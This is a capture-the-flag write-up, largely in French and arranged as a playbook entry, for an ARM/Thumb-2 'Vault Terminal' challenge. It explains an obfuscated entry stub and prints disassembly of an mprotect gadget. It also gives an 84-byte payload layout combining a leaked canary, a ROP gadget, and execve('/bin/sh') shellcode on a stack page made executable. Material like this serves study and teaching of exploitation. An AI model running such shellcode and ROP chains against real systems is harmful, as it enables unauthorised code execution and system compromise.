# PWN#Alpha — Vault Terminal ARM (mprotect + shellcode sur la pile)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD4B8B2C17042D11`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: pwn/vault-alpha-beta.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/vault-alpha-beta.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

Troisième recompilation du même source « Vault Terminal », cette fois ARM/Thumb-2, dynamiquement lié et stripped. Comme PWN#Beta (MIPS), le binaire téléchargé a sa section .data volontairement effacée, ce qui provoque un segfault dans son stub d'entrée obfusqué avant d'atteindre main. Le stub d'entrée (e_entry = 0x9e1, Thumb) décode un saut via XOR avec une clé dérivée d'un pointeur .data relocalisé (R_ARM_RELATIVE) XORé avec une constante fixe (0x426f6772 — la même constante que dans le trampoline MIPS de PWN#Beta, confirmant un packer commun). Dans le binaire distribué, le mot .data nécessaire est mis à zéro — crash immédiat.

## Concept

Troisième recompilation du même source « Vault Terminal », cette fois ARM/Thumb-2, dynamiquement lié et stripped. Comme PWN#Beta (MIPS), le binaire téléchargé a sa section .data volontairement effacée, ce qui provoque un segfault dans son stub d'entrée obfusqué avant d'atteindre main. Le stub d'entrée (e_entry = 0x9e1, Thumb) décode un saut via XOR avec une clé dérivée d'un pointeur .data relocalisé (R_ARM_RELATIVE) XORé avec une constante fixe (0x426f6772 — la même constante que dans le trampoline MIPS de PWN#Beta, confirmant un packer commun). Dans le binaire distribué, le mot .data nécessaire est mis à zéro — crash immédiat.

## Objective

Reproduce the documented solution for PWN#Alpha — Vault Terminal ARM (mprotect + shellcode sur la pile) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Le gadget mprotect-shellcode réutilisable
- Payload (buffer message, 84 octets)
- Resultat

## Tools

objdump, radare2

## Phases

### exploitation: Le gadget mprotect-shellcode réutilisable

Une seconde couche d'obfuscation (0x988–0x9de) XOR-déchiffre un blob de 36 octets puis fait mprotect + jump. La queue de ce stub est réutilisable telle quelle : Atterrir ici avec r3 = une adresse dans le buffer, et toute la page devient RWX, puis l'exécution saute dans le buffer (r3+1). Le chaînon manquant : un pop {r3, pc} à 0x676.

Documented artifact:
0x9c2: mov  r0, r3
0x9c4: movw r1, #0xf000
0x9c8: movt r1, #0xffff        ; r1 = 0xfffff000
0x9cc: ands r0, r1              ; r0 = page_align_down(r3)
0x9ce: movs r1, #1
0x9d0: lsls r1, r1, #0xc        ; r1 = 0x1000
0x9d2: movs r2, #7              ; PROT_READ|WRITE|EXEC
0x9d4: movw r7, #0x7d           ; SYS_mprotect = 125
0x9d8: svc  #0
0x9da: add.w r3, r3, #1         ; set Thumb bit
0x9de: bx   r3

### analysis: Payload (buffer message, 84 octets)

PIE_BASE = 0x400000 confirme depuis une trace qemu-arm locale. Flux : vuln retourne vers pop{r3,pc} qui met r3=BUFFER_ADDR puis saute vers le gadget mprotect qui rend la page RWX, et bx r3+1 saute dans le shellcode pour execve("/bin/sh",0,0).

Documented artifact:
[0:28)   Shellcode Thumb : mov r0,pc; add r0,#0x10; mov r1,#0; mov r2,#0;
         mov r7,#11 (execve); svc #0;  puis b"/bin/sh\x00"
[28:64)  padding
[64:68)  p32(canary_fuite)
[68:72)  padding (ancien r7)
[72:76)  p32(0x400676 | 1)        # pop {r3, pc}
[76:80)  p32(BUFFER_ADDR)         # -> r3  (pointe sur le shellcode en offset 0)
[80:84)  p32(0x4009c2 | 1)        # -> pc  (gadget mprotect-tail)

### analysis: Resultat

Flag lu dans /flag/flag.txt apres obtention d'un shell sur le socket.

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `pwn/vault-alpha-beta.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/vault-alpha-beta.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
